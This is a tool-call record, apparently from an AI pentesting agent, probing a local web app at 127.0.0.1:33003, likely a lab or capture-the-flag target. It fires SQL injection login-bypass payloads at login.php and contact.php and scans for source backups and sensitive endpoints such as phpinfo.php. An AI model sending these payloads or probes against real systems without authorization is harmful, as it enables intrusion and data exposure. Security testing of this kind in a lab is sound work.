# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"login_pwd_injection","params":{"concurrent":1,"form":{"password":"{{params::row(p)}}","username":"{{params::row(u)}}"},"fuzztag":true,"max-body-size":1300,"max-requests":6,"method":"POST","timeout":10,"url":"http://127.0.0.1:33003/login.php","variables":{"p":["","'","' OR '1'='1","' OR 1=1-- -","x' OR 1=1#","\\' OR 1=1-- -"],"u":["admin","x","x","x","x","x"]}},"reason":"测试 password 字段 SQL 注入","tool_name":"do_http_request"},{"identifier":"source_backup_probe","params":{"fuzztag":true,"max-body-size":800,"max-requests":9,"timeout":10,"url":"http://127.0.0.1:33003{{params(path)}}","variables":{"path":["/login.phps","/login.php.bak","/login.php~","/login.php.swp","/index.phps","/index.php.bak","/.DS_Store","/phpinfo.php","/server-status"]}},"reason":"探测源码泄露与敏感端点","tool_name":"do_http_request"},{"identifier":"contact_sqli_test","params":{"form":{"email":"a@b.c","message":"' OR 1=1 -- -","name":"admin'-- -"},"method":"POST","timeout":10,"url":"http://127.0.0.1:33003/contact.php"},"reason":"测试 contact 表单存储型注入报错","tool_name":"do_http_request"}],"identifier":"probe_pwd_and_files"}
```

